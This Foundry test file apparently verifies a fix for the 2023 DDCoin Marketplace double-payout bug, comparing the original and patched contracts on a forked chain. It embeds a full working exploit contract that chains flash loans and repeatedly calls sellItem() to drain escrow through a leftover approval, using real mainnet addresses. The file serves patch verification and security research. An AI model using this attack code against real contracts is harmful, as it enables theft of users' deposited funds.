// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the DDCoin Marketplace (June 2023) double payout.
//
// The fix (patch/fix.diff): sellItem() no longer calls usdt.approve(msg.sender, _amount)
// before paying the seller with usdt.transfer(...). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/Marketplace.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-DDCoin_exp --match-path test/DDCoin_patch.sol -vv

interface IMarketPlacePatch {
    struct SellListing {
        uint256 itemId;
        uint256 index;
        uint256 price;
        uint256 amount;
        uint256 time;
        address buyer;
        address seller;
    }

    function currenyId() external view returns (uint256);
    function charge_address() external view returns (address);
    function items(
        uint256 id
    ) external view returns (uint256 price, uint256 amount, uint256 totalAmount, uint256 index, uint256 time, address buyer);
    function listItem(uint256 _amount, address invite) external returns (uint256);
    function sellItem(
        uint256 _amount
    ) external returns (SellListing memory);
}

IERC20 constant BUSDT_ = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant DD_ = IERC20(0x50ab0D88045F540b8B79C8A7Dc25790dB493BBC5);
IMarketPlacePatch constant MARKET = IMarketPlacePatch(0xb3a636ac4c271e6CD962caD98Eae9Cf71f5A49c8);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant ADDR_TO_INVITE = 0x693166710b501e3379Cf104e5AaA803aF6CbbF1A;

/// The DeFiHackLabs attack from test/DDCoin_exp.sol (testExploit + DPPFlashLoanCall +
/// HelperContract), moved into its own contract so it can run against both versions.
contract DDAttacker {
    IDPPOracle constant DPPOracle1 = IDPPOracle(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
    IDPPOracle constant DPPOracle2 = IDPPOracle(0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A);
    IDPPOracle constant DPPOracle3 = IDPPOracle(0x26d0c625e5F5D6de034495fbDe1F6e9377185618);
    IDPPOracle constant DPP = IDPPOracle(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
    IDPPOracle constant DPPAdvanced = IDPPOracle(0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d);

    function run() external {
        DPPOracle1.flashLoan(0, BUSDT_.balanceOf(address(DPPOracle1)), address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        if (msg.sender == address(DPPOracle1)) {
            DPPOracle2.flashLoan(0, BUSDT_.balanceOf(address(DPPOracle2)), address(this), new bytes(1));
        } else if (msg.sender == address(DPPOracle2)) {
            DPPOracle3.flashLoan(0, BUSDT_.balanceOf(address(DPPOracle3)), address(this), new bytes(1));
        } else if (msg.sender == address(DPPOracle3)) {
            DPP.flashLoan(0, BUSDT_.balanceOf(address(DPP)), address(this), new bytes(1));
        } else if (msg.sender == address(DPP)) {
            DPPAdvanced.flashLoan(0, BUSDT_.balanceOf(address(DPPAdvanced)), address(this), new bytes(1));
        } else {
            BUSDT_.approve(address(MARKET), type(uint256).max);
            BUSDT_.approve(address(ROUTER), type(uint256).max);
            DD_.approve(address(MARKET), type(uint256).max);

            MARKET.listItem(500e18, ADDR_TO_INVITE);

            DDHelper ordersPlacer = new DDHelper();
            BUSDT_.transfer(address(ordersPlacer), 500e18);
            ordersPlacer.placeOrder();

            for (uint256 i; i < 100; ++i) {
                (,, uint256 totalAmount,,,) = MARKET.items(MARKET.currenyId());
                swapBUSDTToDD(totalAmount / 20);
                MARKET.sellItem(totalAmount);
                BUSDT_.transferFrom(address(MARKET), address(this), BUSDT_.allowance(address(MARKET), address(this)));
            }
        }
        BUSDT_.transfer(msg.sender, quoteAmount);
    }

    function swapBUSDTToDD(
        uint256 amountOut
    ) internal {
        address[] memory path = new address[](2);
        path[0] = address(BUSDT_);
        path[1] = address(DD_);
        ROUTER.swapTokensForExactTokens(
            amountOut, BUSDT_.balanceOf(address(this)), path, address(this), block.timestamp + 100
        );
    }
}

contract DDHelper {
    function placeOrder() external {
        BUSDT_.approve(address(MARKET), type(uint256).max);
        MARKET.listItem(500e18, msg.sender);
    }
}

contract DDCoinPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb3a636ac4c271e6cd962cad98eae9cf71f5a49c8.hex";
    uint256 constant ORDERS = 100; // the PoC fills the next 100 buy-orders
    uint256 constant OWN_DEPOSITS = 1000e18; // the attacker's two 500-BUSDT listItem() deposits
    uint256 constant LIMIT_AMOUNT_SLOT = 25; // Marketplace.limitAmount (forge inspect storageLayout)

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_714_107);
        vm.label(address(BUSDT_), "BUSDT");
        vm.label(address(DD_), "DD");
        vm.label(address(MARKET), "MarketPlace");
        vm.label(address(ROUTER), "Router");
    }

    function _applyPatch() internal {
        vm.etch(address(MARKET), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// BUSDT the next ORDERS buy-orders hold in escrow (each is filled in full by the loop).
    function _nextOrdersTotal() internal view returns (uint256 total) {
        uint256 id = MARKET.currenyId();
        for (uint256 i; i < ORDERS; ++i) {
            (, uint256 amount,,,,) = MARKET.items(id + i);
            total += amount;
        }
    }

    function _attack() internal returns (DDAttacker attacker, uint256 marketBefore, uint256 filled) {
        marketBefore = BUSDT_.balanceOf(address(MARKET));
        filled = _nextOrdersTotal();
        attacker = new DDAttacker{salt: keccak256("DDCoin patch test")}();
        attacker.run();
        emit log_named_decimal_uint("orders filled (BUSDT)", filled, 18);
        emit log_named_decimal_uint("attacker BUSDT after", BUSDT_.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("Marketplace BUSDT before", marketBefore, 18);
        emit log_named_decimal_uint("Marketplace BUSDT after", BUSDT_.balanceOf(address(MARKET)), 18);
    }

    /// Control: the unpatched Marketplace pays every filled order twice (same attack, same fork block).
    function test_vulnerable_escrowPaysTwice() public {
        (DDAttacker attacker, uint256 marketBefore, uint256 filled) = _attack();
        assertEq(BUSDT_.balanceOf(address(attacker)), 126_409_238_724_569_852_974_088, "PoC profit");
        // The escrow loses each filled order twice: once by transfer (+fee), once by the allowance.
        assertEq(BUSDT_.balanceOf(address(MARKET)), marketBefore + OWN_DEPOSITS - 2 * filled, "paid twice");
        // The attacker ends with more than the 99.5% seller share of every order it filled.
        assertGt(BUSDT_.balanceOf(address(attacker)) + OWN_DEPOSITS, filled * 995 / 1000, "double payout");
    }

    /// The patched contract: the same attack runs, but each order is paid out exactly once.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (DDAttacker attacker, uint256 marketBefore, uint256 filled) = _attack();
        assertEq(BUSDT_.allowance(address(MARKET), address(attacker)), 0, "no allowance left behind");
        // The escrow pays each filled order once and keeps every other user's deposit.
        assertEq(BUSDT_.balanceOf(address(MARKET)), marketBefore + OWN_DEPOSITS - filled, "paid once");
        // The attacker gets at most the 99.5% seller share of the orders it filled, no second copy.
        assertLe(BUSDT_.balanceOf(address(attacker)) + OWN_DEPOSITS, filled * 995 / 1000, "single payout");
    }

    /// The patch keeps selling working: an honest seller is paid 99.5%, the fee and the DD go out as before.
    function test_patched_sellItemPaysSellerOnce() public {
        _applyPatch();
        address alice = makeAddr("alice");
        // Selling credit, as Marketplace.setLimitAmount(alice, 1000e18) by the owner would grant it.
        vm.store(address(MARKET), keccak256(abi.encode(alice, LIMIT_AMOUNT_SLOT)), bytes32(uint256(1000e18)));
        deal(address(DD_), alice, 100e18);

        uint256 id = MARKET.currenyId();
        (uint256 price, uint256 amount,,,, address buyer) = MARKET.items(id);
        address feeTo = MARKET.charge_address();
        uint256 marketBefore = BUSDT_.balanceOf(address(MARKET));
        uint256 feeBefore = BUSDT_.balanceOf(feeTo);
        uint256 buyerDDBefore = DD_.balanceOf(buyer);

        vm.startPrank(alice);
        DD_.approve(address(MARKET), type(uint256).max);
        MARKET.sellItem(amount);
        vm.stopPrank();

        assertEq(BUSDT_.balanceOf(alice), amount * 995 / 1000, "seller paid 99.5%");
        assertEq(BUSDT_.balanceOf(feeTo) - feeBefore, amount * 5 / 1000, "0.5% fee");
        assertEq(BUSDT_.balanceOf(address(MARKET)), marketBefore - amount, "escrow releases the order once");
        assertEq(DD_.balanceOf(buyer) - buyerDDBefore, amount / price * 100, "buyer receives its DD");
        assertEq(BUSDT_.allowance(address(MARKET), alice), 0, "no allowance left behind");
        assertEq(MARKET.currenyId(), id + 1, "order filled, book advances");
    }
}
